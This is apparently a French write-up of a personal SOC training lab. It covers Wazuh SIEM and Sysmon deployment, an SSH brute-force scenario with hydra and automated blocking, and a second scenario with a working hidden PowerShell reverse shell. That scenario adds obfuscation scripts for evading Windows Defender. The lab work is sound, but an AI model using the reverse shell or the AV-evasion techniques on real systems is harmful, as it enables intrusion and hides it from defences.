# Lab SOC — Détection et réponse aux incidents sur EVE-NG

> Mise en place d'un environnement de cybersécurité offensif et défensif sur EVE-NG, intégrant un SIEM Wazuh, des agents de supervision et deux scénarios d'attaque documentés de bout en bout. Lab réalisé dans un cadre personnel à des fins de formation en cybersécurité. Réalisé dans un environnement isolé, aucun système de production impliqué.

## Table des matières

- [1. Mise en place de l'environnement](#1-mise-en-place-de-lenvironnement)
  - [1.1 Topologie du lab](#11-topologie-du-lab)
  - [1.2 Tableau des machines](#12-tableau-des-machines)
  - [1.3 Configuration initiale des machines Linux](#13-configuration-initiale-des-machines-linux)
  - [1.4 Accès distant et NAT](#14-accès-distant-et-nat)
  - [1.5 Informations utiles (bonus)](#15-informations-utiles-bonus)
- [2. Déploiement de Wazuh](#2-déploiement-de-wazuh)
  - [2.1 Installation all-in-one](#21-installation-all-in-one)
  - [2.2 Vérification des services](#22-vérification-des-services)
  - [2.3 Accès au dashboard](#23-accès-au-dashboard)
- [3. Instrumentation des endpoints](#3-instrumentation-des-endpoints)
  - [3.1 Agent Wazuh sur Linux (linux-user)](#31-agent-wazuh-sur-linux-linux-user)
  - [3.2 Agent Wazuh sur Windows (win-user)](#32-agent-wazuh-sur-windows-win-user)
  - [3.3 Agent Wazuh sur linux-SIEM (auto-supervision)](#33-agent-wazuh-sur-linux-siem-auto-supervision)
  - [3.4 Installation et configuration de Sysmon (win-user)](#34-installation-et-configuration-de-sysmon-win-user)
  - [3.5 Collecte des logs Sysmon par Wazuh](#35-collecte-des-logs-sysmon-par-wazuh)
  - [3.6 Règles Wazuh communautaires pour Sysmon](#36-règles-wazuh-communautaires-pour-sysmon)
- [4. Scénario 1 : Brute force SSH et réponse active](#4-scénario-1--brute-force-ssh-et-réponse-active)
  - [4.1 Objectif](#41-objectif)
  - [4.2 Phase de reconnaissance](#42-phase-de-reconnaissance)
  - [4.3 Préparation des dictionnaires](#43-préparation-des-dictionnaires)
  - [4.4 Règle de détection Wazuh native](#44-règle-de-détection-wazuh-native)
  - [4.5 Règle personnalisée : corrélation temporelle](#45-règle-personnalisée--corrélation-temporelle)
  - [4.6 Réponse active automatisée](#46-réponse-active-automatisée)
  - [4.7 Validation du blocage](#47-validation-du-blocage)
- [5. Scénario 2 : ReverseShell et logs sysmon](#5-scénario-2--reverseshell-et-logs-sysmon)
  - [5.2 Objectif](#52-objectif)
  - [5.3 Choix de l'outil - Vilain](#53-choix-de-loutil---vilain)
  - [Structure du payload powershell](#structure-du-payload-powershell)
  - [5.4 Techniques d'obfuscation PowerShell](#54-techniques-dobfuscation-powershell)
- [6. Résultats et enseignements](#6-résultats-et-enseignements)
  - [6.1 Ce que ce lab démontre](#61-ce-que-ce-lab-démontre)
  - [6.2 Limites identifiées](#62-limites-identifiées)

## 1. Mise en place de l'environnement
### 1.1 Topologie du lab

![/Images/LAB-SOC_EVE-NG-Topologie.png](Images/LAB-SOC_EVE-NG-Topologie.png)

### 1.2 Tableau des machines
| Machine         | Rôle                     | OS           | Adresse IP   | Credentials  |
| --------------- | ------------------------ | ------------ | ------------ | ------------ |
| pfSense         | Firewall / routeur       | FreeBSD      | 192.168.0.1  | admin:admin  |
| win-user        | Endpoint Windows (cible) | Windows 10   | DHCP         | user:test    |
| linux-user      | Endpoint Linux (cible)   | Ubuntu 22.04 | 192.168.0.13 | user:Test123 |
| linux-SIEM      | Serveur Wazuh            | Ubuntu 22.04 | 192.168.0.2  | root:root    |
| linux-attaquant | Machine offensive        | Ubuntu 22.04 | 192.168.0.14 | root:root    |

### 1.3 Configuration initiale des machines Linux

Chaque machine Linux a été renommée pour éviter les conflits d'identification avec le manager Wazuh, et pour disposer d'une IP stable via DHCP.

```bash
# Renommer le hostname
hostnamectl set-hostname linux-user   # adapter selon la machine

# Regénérer un machine-id unique (évite les conflits DHCP sur VMs clonées)
rm /etc/machine-id
rm /var/lib/dbus/machine-id
systemd-machine-id-setup

# Renouveler le bail DHCP
dhclient -r && dhclient
ip a
```

> **Pourquoi regénérer le machine-id ?** Les VMs clonées depuis une même image partagent le même identifiant DHCP, ce qui conduit le serveur à leur attribuer la même adresse IP. La regénération du `machine-id` garantit l'unicité de chaque machine sur le réseau.

Petit tweak pour afficher uniquement les images prêtes à l'emploie sur EVE-NG :
```
cd /opt/unetlab/html/includes
mv config.php.distribution config.php
```

### 1.4 Accès distant et NAT

Configuration d'une règle pour autorisé la connexion en HTTP sur l'interface WAN.

L'accès au dashboard Wazuh depuis le poste de travail a été rendu possible via une règle NAT sur pfSense, redirigeant le port `4343` de l'interface WAN vers le port `443` de `linux-SIEM`. Une règle similaire a également été mise en place pour accéder en ssh à la machine `linux-SIEM`. 

> L'ensemble de ces règles sont mises en place pour des raisons pratiques à ne surtout pas reproduire en production.

Exemple d'une redirection :
![LAB-SOC_NAT-rule-ssh.png](Images/LAB-SOC_NAT-rule-ssh.png)
### 1.5 Informations utiles (bonus)

#### pfSense
Commandes utiles sur pfSene :
```bash
# Désactiver / réactiver le firewall pfSense en ligne de commande
pfctl -d   # désactiver
pfctl -e   # réactiver
```

Mise en place d'un service DHCP avec mise en place d'une IP statique pour le serveur qui héberge le SIEM.

range dhcp 192.168.0.10 : 192.168.0.250
ip du serveur 192.168.0.2

#### EVE-NG
Lors de l'installation de la machine windows sous EVE-NG, on peut initier la machine directement en ligne de commande sans passer par les manipulation sur la GUI et l'ID du lab

```
/opt/qemu-2.4.0/bin/qemu-system-x86_64 \
  -enable-kvm \
  -m 2048 \
  -smp 2 \
  -hda hda.qcow2 \
  -cdrom cdrom.iso \
  -boot d \
  -vnc 0.0.0.0:1
```

Le numéro sur VNC représente le port cible 5900 + x

Utilisation de mobaxterm pour les multiples fenêtres vnc, ssh et rdp.
## 2. Déploiement de Wazuh

### 2.1 Installation all-in-one

Wazuh a été déployé sur `linux-SIEM` en mode **all-in-one**, regroupant sur une seule machine les trois composants de la stack : l'**indexer** (OpenSearch), le **manager** et le **dashboard**.

```bash
curl -sO https://packages.wazuh.com/4.14/wazuh-install.sh && \
  sudo bash ./wazuh-install.sh -a
```

> Les credentials générés à l'installation sont à conserver précieusement  — ils sont nécessaires pour accéder à l'API et au dashboard.

### 2.2 Vérification des services

```bash
systemctl status wazuh-manager
systemctl status wazuh-indexer
systemctl status wazuh-dashboard
```

### 2.3 Accès au dashboard

```
URL   : https://192.168.1.121:4343
Login : admin / <mot de passe généré>
```

## 3. Instrumentation des endpoints

### 3.1 Agent Wazuh sur Linux (linux-user)

```bash
# Ajout du dépôt Wazuh
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | gpg --no-default-keyring \
  --keyring gnupg-ring:/usr/share/keyrings/wazuh.gpg --import
chmod 644 /usr/share/keyrings/wazuh.gpg

echo "deb [signed-by=/usr/share/keyrings/wazuh.gpg] \
  https://packages.wazuh.com/4.x/apt/ stable main" \
  | tee /etc/apt/sources.list.d/wazuh.list

apt update
WAZUH_MANAGER="192.168.0.2" apt install wazuh-agent

systemctl daemon-reload
systemctl enable --now wazuh-agent
```

![LAB-SOC_AgentsPannel.png](Images/LAB-SOC_AgentsPannel.png)
### 3.2 Agent Wazuh sur Windows (win-user)

L'agent a été installé via le MSI officiel en spécifiant l'adresse du manager :

```powershell
wazuh-agent-4.14.4-1.msi /q WAZUH_MANAGER="192.168.0.2"
NET START WazuhSvc
```

### 3.3 Agent Wazuh sur linux-SIEM (auto-supervision)

Le serveur Wazuh ne se monitore pas lui-même par défaut. Pour superviser la machine hébergeant le SIEM, l'agent pointe vers `127.0.0.1` :

```xml
<client>
  <server>
    <address>127.0.0.1</address>
    <port>1514</port>
    <protocol>tcp</protocol>
  </server>
  <enrollment>
    <agent_name>linux-siem</agent_name>
  </enrollment>
</client>
```

> **Attention :** installer `wazuh-agent` et `wazuh-manager` sur la même machine provoque un conflit de paquets — les deux partagent `/var/ossec/`. apt supprime automatiquement le manager. Il faut donc utiliser la configuration ci-dessus plutôt que d'installer l'agent séparément.

### 3.4 Installation et configuration de Sysmon (win-user)

**Sysmon** (System Monitor) est un pilote Windows qui enrichit considérablement la télémétrie de sécurité. Il permet de journaliser les créations de processus, connexions réseau, modifications de fichiers et bien d'autres événements qui ne sont pas capturés nativement par Windows Event Log.

```powershell
# Télécharger Sysmon
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/Sysmon.zip" `
  -OutFile "Sysmon.zip"
Expand-Archive Sysmon.zip

# Télécharger la configuration communautaire SwiftOnSecurity
Invoke-WebRequest `
  -Uri "https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/refs/heads/master/sysmonconfig-export.xml" `
  -OutFile "sysmonconfig.xml"

# Installer
cd Sysmon
.\Sysmon64.exe -accepteula -i ..\sysmonconfig.xml

# Vérifier
Get-Service Sysmon64
```

Une fois installé on peut vérifier la présence d'évenement dans l'observateur d'évenement `Application and Service Logs > Microsoft > Windows > Sysmon > Operational`

![LAB-SOC_EventsSysmon.png](Images/LAB-SOC_EventsSysmon.png)

**Pourquoi la configuration SwiftOnSecurity ?**

Cette configuration de référence, maintenue par la communauté cybersécurité, présente plusieurs avantages clés :

- **Éprouvée en production** — utilisée dans de nombreux SOC réels
- **Exclusions des faux positifs classiques** — réduit le bruit sur les environnements Windows standard
- **Annotations MITRE ATT&CK** — chaque règle référence les TTP correspondantes
- **Extensible** — sert de base solide pour des personnalisations spécifiques à l'environnement

### 3.5 Collecte des logs Sysmon par Wazuh

**Sur win-user**, ajouter le canal Sysmon dans la configuration de l'agent :

```xml
<!-- C:\Program Files (x86)\ossec-agent\ossec.conf -->
<ossec_config>
  <localfile>
    <location>Microsoft-Windows-Sysmon/Operational</location>
    <log_format>eventchannel</log_format>
  </localfile>
</ossec_config>
```

**Sur linux-SIEM**, configurer le manager pour collecter les canaux Windows :

```xml
<!-- /var/ossec/etc/ossec.conf -->
<localfile>
  <log_format>eventchannel</log_format>
  <location>Security</location>
</localfile>

<localfile>
  <log_format>eventchannel</log_format>
  <location>System</location>
</localfile>

<localfile>
  <log_format>eventchannel</log_format>
  <location>Microsoft-Windows-Sysmon/Operational</location>
</localfile>
```

### 3.6 Règles Wazuh communautaires pour Sysmon

Pour améliorer la détection des événements Sysmon, des règles additionnelles maintenues par la communauté SOCFortress ont été intégrées :

```bash
curl -so ~/wazuh_socfortress_rules.sh \
  https://raw.githubusercontent.com/socfortress/Wazuh-Rules/main/wazuh_socfortress_rules.sh \
  && bash ~/wazuh_socfortress_rules.sh
```

## 4. Scénario 1 — Brute force SSH et réponse active

### 4.1 Objectif

Simuler une attaque par force brute SSH depuis `linux-attaquant` vers `linux-user`, valider la détection automatique par Wazuh et démontrer la réponse active bloquant l'IP source sans intervention humaine.

### 4.2 Phase de reconnaissance

```bash
root@ubuntu:~# nmap -sn 192.168.0.0/24 --exclude 192.168.0.14 \
  -oG - | awk '/Up$/{print $2}' > targets.txt

root@ubuntu:~# cat targets.txt
192.168.0.2
192.168.0.12
192.168.0.13
192.168.0.254

nmap -iL targets.txt -O

...
Nmap scan report for 192.168.0.13
Host is up (0.00071s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.14 (Ubuntu Linux; protocol 2.0)
...
```

### 4.3 Préparation des dictionnaires
Création de users.txt et de passwords.txt
```bash
root@ubuntu:~# cat /tmp/passwords.txt
123456
password
password123
admin
root
test
azerty
qwerty

root@ubuntu:~# cat /tmp/users.txt
root
admin
testuser
user

hydra -L users.txt -P passwords.txt 192.168.0.13 ssh
[22][ssh] host: 192.168.0.13   login: root   password: root
1 of 1 target successfully completed, 1 valid password found
```
### 4.4 Règle de détection Wazuh native

![LAB-SOC_Dashboard-Alert.png](Images/LAB-SOC_Dashboard-Alert.png)
![LAB-SOC_Rule40112.png](Images/LAB-SOC_Rule40112.png)

La règle `5760` est déclenchée sur chaque échec d'authentification SSH. Elle sert de base à notre règle personnalisée.

```xml
<rule id="5760" level="5">
    <if_sid>5700,5716</if_sid>
    <match>Failed password|Failed keyboard|authentication error</match>
    <description>sshd: authentication failed.</description>
    <mitre>
      <id>T1110.001</id>
      <id>T1021.004</id>
    </mitre>
    <group>authentication_failed,gdpr_IV_35.7.d,gdpr_IV_32.2,gpg13_7.1,hipaa_164.312.b,nist_800_53_AU.14,nist_800_53_AC>
  </rule>
```

### 4.5 Règle personnalisée — corrélation temporelle
> Source : https://documentation.wazuh.com/current/user-manual/ruleset/rules/custom.html


Dans le fichier `/var/ossec/etc/rules/local_rules.xml`
```xml
<group name="local,sshd,">
  <rule id="100001" level="10" frequency="5" timeframe="60">
    <if_matched_sid>5760</if_matched_sid>
    <description>Brute force SSH détecté</description>
  </rule>
</group>
```

| Paramètre        | Valeur | Signification                                       |
| ---------------- | ------ | --------------------------------------------------- |
| `id`             | 100001 | Identifiant unique (>100000 pour les règles custom) |
| `level`          | 10     | Sévérité haute sur une échelle de 0 à 15            |
| `frequency`      | 5      | Nombre de correspondances pour déclencher l'alerte  |
| `timeframe`      | 60     | Fenêtre d'observation en secondes                   |
| `if_matched_sid` | 5760   | Se déclenche sur la base de la règle SSH native     |

### 4.6 Réponse active automatisée

La réponse active permet à Wazuh de **bloquer automatiquement l'IP attaquante via iptables** sur l'agent cible, sans aucune intervention humaine.

Dans le fichier `/var/ossec/etc/ossec.conf` on ajoute la réponse active.
```xml
  <active-response>
    <command>firewall-drop</command>
    <location>all</location>
    <rules_id>100001</rules_id>
    <timeout>600</timeout>
  </active-response>
```

> **Note sur `location` :** la valeur `all` exécute la commande sur tous les agents connectés. Dans ce scénario, le blocage s'applique sur `linux-user` où arrivent les connexions SSH — c'est le comportement souhaité. En production, `defined-agent` permettrait de cibler uniquement la machine concernée.

```bash
systemctl restart wazuh-manager
```

### 4.7 Validation du blocage
On relance le Brute Force SSH qui se fait interrompre.
![LAB-SOC_HydraFailed.png](Images/LAB-SOC_HydraFailed.png)

Les alertes suivantes sont observables dans `Threat Intelligence → Events` en filtrant sur `agent.name: linux-user` :
![LAB-SOC_Log-ruleID100001.png](Images/LAB-SOC_Log-ruleID100001.png)

| Règle  | Description               | Déclencheur               |
| ------ | ------------------------- | ------------------------- |
| 5760   | SSH authentication failed | Chaque tentative échouée  |
| 100001 | Brute force SSH détecté   | 5 échecs en 60 secondes   |
| 651    | Active response triggered | Blocage firewall effectué |

On peut également valider l'application du blocage en consultant la configuration `iptables` de l'hôte :
![LAB-SOC_ActiveResponses.png](Images/LAB-SOC_ActiveResponses.png)

## 5. Scénario 2 — ReverseShell et logs sysmon
### 5.2 Objectif

Établir un reverse shell depuis `win-user` vers `linux-attaquant` en contournant Windows Defender, et analyser la détection comportementale par Wazuh via les événements Sysmon.
**Machines** : linux-attaquant → win-user

```
linux-attaquant                          win-user
     │                                      │
     │  1. Génération du payload PowerShell │
     │◄─────────────────────────────────────│
     │                                      │
     │  2. Exécution du payload             │
     │◄─────────────────────────────────────│
     │                                      │
     │  3. Reverse shell établi (port 4443) │
     │◄─────────────────────────────────────│
     │                                      │       linux-SIEM
     │                        Sysmon Event ID 3 ────►│
     │                        Sysmon Event ID 1 ────►│
```

### 5.3 Choix de l'outil - Vilain

Vilain est un framework qui peut gérer plusieurs sessions TCP en parallèles. Il dispose également de template de payload customizable.  

```shell
git clone https://github.com/t3l3machus/Villain
cd ./Villain
pip3 install -r requirements.txt
sudo apt update && sudo apt install gnome-terminal
```


Villain démarre plusieurs handlers simultanément :

| Port | Handler |
|------|---------|
| 6501 | Team Server |
| 4443 | Reverse TCP Multi-Handler |
| 8080 | HoaxShell Multi-Handler |
| 8888 | HTTP File Smuggler |

### Structure du payload powershell
```powershell
Start-Process $PSHOME\powershell.exe -ArgumentList {

  # 1. Connexion TCP vers l'attaquant (reverse shell)
  $client = New-Object System.Net.Sockets.TCPClient('LHOST', LPORT)
  $stream = $client.GetStream()

  # 2. Buffer de réception
  [byte[]]$bytes = 0..65535 | %{0}

  # 3. Boucle principale — lecture et exécution des commandes
  while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i)

    # Invoke-Expression exécute dynamiquement la commande reçue
    $sendback = (iex $data 2>&1 | Out-String)

    # Renvoi du résultat avec prompt PowerShell simulé
    $sendback2 = $sendback + 'PS ' + (gl) + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte, 0, $sendbyte.Length)
    $stream.Flush()
  }
  $client.Close()

} -WindowStyle Hidden   # Exécution silencieuse, sans fenêtre visible
```

**Points clés :**
- `Start-Process ... -WindowStyle Hidden` : lance le processus PowerShell en arrière-plan, sans fenêtre visible pour l'utilisateur
- `Invoke-Expression` (`iex`) : exécute dynamiquement les commandes reçues depuis l'attaquant
- La victime initie la connexion vers l'attaquant — le trafic sortant est rarement filtré par les firewalls d'entreprise

### 5.4 Techniques d'obfuscation PowerShell

Windows Defender détecte les payloads génériques via leurs signatures. Pour contourner cette détection, trois techniques d'obfuscation ont été appliquées, tirées des principes de la **PowerShell Obfuscation Bible**.

#### Notion d'entropie

Avant toute obfuscation, il est essentiel de comprendre le concept d'**entropie de Shannon**. Plus un texte est imprévisible (caractères aléatoires, UUIDs, encodage base64), plus son entropie est élevée — et plus les moteurs AV le considèrent comme suspect. L'objectif est donc de produire un payload à **faible entropie** tout en restant fonctionnel.

```python
import math

def entropy(string):
    """Calcule l'entropie de Shannon d'une chaîne encodée en UTF-8."""
    unicode_string = string.decode('utf-8')
    prob = [
        float(unicode_string.count(c)) / len(unicode_string)
        for c in dict.fromkeys(list(unicode_string))
    ]
    return -sum([p * math.log(p) / math.log(2.0) for p in prob])

with open("payload.txt", "rb") as f:
    print(entropy(f.read()))
```

#### Technique 1 — Renommage des variables

Remplacer les noms de variables reconnaissables (`$client`, `$stream`, `$bytes`) par des chaînes uniformes de longueur aléatoire. Une chaîne répétitive d'un seul caractère maintient une **entropie basse** contrairement à des identifiants aléatoires.

```python
import shutil, random, re

taille_list = []
shutil.copyfile("template.txt", "updated_template.txt")

with open("template.txt") as f:
    contents = f.read()

    # Identifier toutes les définitions de variables ($var =)
    variable_definitions = re.findall(r'\$[a-zA-Z0-9_]*[ ]{0,}=', contents)
    variable_definitions.sort(key=len, reverse=True)

    # Remplacer chaque variable par une chaîne de "f" répétés
    for var in variable_definitions:
        taille = random.randint(25, 50)
        while taille in taille_list:
            taille = random.randint(25, 50)
        taille_list.append(taille)
        contents = contents.replace(var[:-2], f'${"f" * taille}')

with open("updated_template.txt", "w") as f:
    f.write(contents)
```

> L'utilisation d'un seul caractère répété (`"f" * n`) est intentionnelle : elle minimise l'entropie du fichier tout en rendant les noms de variables méconnaissables par les signatures AV.

#### Technique 2 — Substitution de commandes par des alias

Certaines commandes PowerShell reconnaissables par les AV peuvent être remplacées par leurs alias natifs ou par des appels indirects via `Get-Command`.

```powershell
# Vérifier les alias disponibles
Get-Alias | findstr "Get-Location"
# Alias  gl  -> Get-Location
# Alias  pwd -> Get-Location
```

Substitution dans le script Python :

```python
# Remplacer (pwd).Path par $(gl) — même résultat, signature différente
contents = contents.replace("(pwd).Path", '$(gl)')
```

#### Technique 3 — Référence indirecte aux commandes

Plutôt qu'appeler `Start-Process` directement (signature connue), utiliser `Get-Command` avec un pattern glob pour référencer la commande de manière indirecte :

```powershell
# Appel indirect via gcm (alias de Get-Command) + wildcard
&(gcm S*rt-P*c*ss) notepad.exe

# Équivalent à :
Start-Process notepad.exe
```

Cette technique substitue le nom littéral de la commande par une résolution dynamique que les signatures statiques ne capturent pas.

#### Résultat

L'application combinée de ces trois techniques a permis de **réduire significativement le score de détection VirusTotal** du payload, le rendant fonctionnel contre Windows Defender en configuration par défaut sur Windows 10.


## 6. Résultats et enseignements

### 6.1 Ce que ce lab démontre

| Compétence | Mise en œuvre |
|-----------|---------------|
| Déploiement SIEM | Installation et configuration de Wazuh (indexer, manager, dashboard) |
| Supervision multi-OS | Agents sur Ubuntu 22.04 et Windows 10 |
| Détection d'intrusion | Règles natives et personnalisées, corrélation temporelle |
| Réponse automatisée | Active response via iptables sans intervention humaine |
| Threat hunting | Analyse forensique via Sysmon et dashboard Wazuh |
| Techniques offensives | Brute force SSH, reverse shell, obfuscation PowerShell |
| Évasion AV | Analyse d'entropie, renommage de variables, alias PowerShell |

### 6.2 Limites identifiées

- **Slow brute force** : une attaque avec un faible débit de tentatives (1 toutes les 30s) contourne la règle basée sur la fréquence. Mitigation : abaisser le `timeframe` ou compléter avec `fail2ban`.
- **Réponse active globale** : `location=all` bloque l'IP sur tous les agents. En production, utiliser `defined-agent` pour cibler uniquement la machine exposée.
- **Obfuscation statique** : les techniques appliquées contournent la détection par signature. Un EDR comportemental (ex. Defender for Endpoint) détecterait malgré tout l'exécution de `Invoke-Expression`.

---

*Lab réalisé dans un cadre personnel à des fins de formation en cybersécurité. Réalisé dans un environnement isolé, aucun système de production impliqué.*

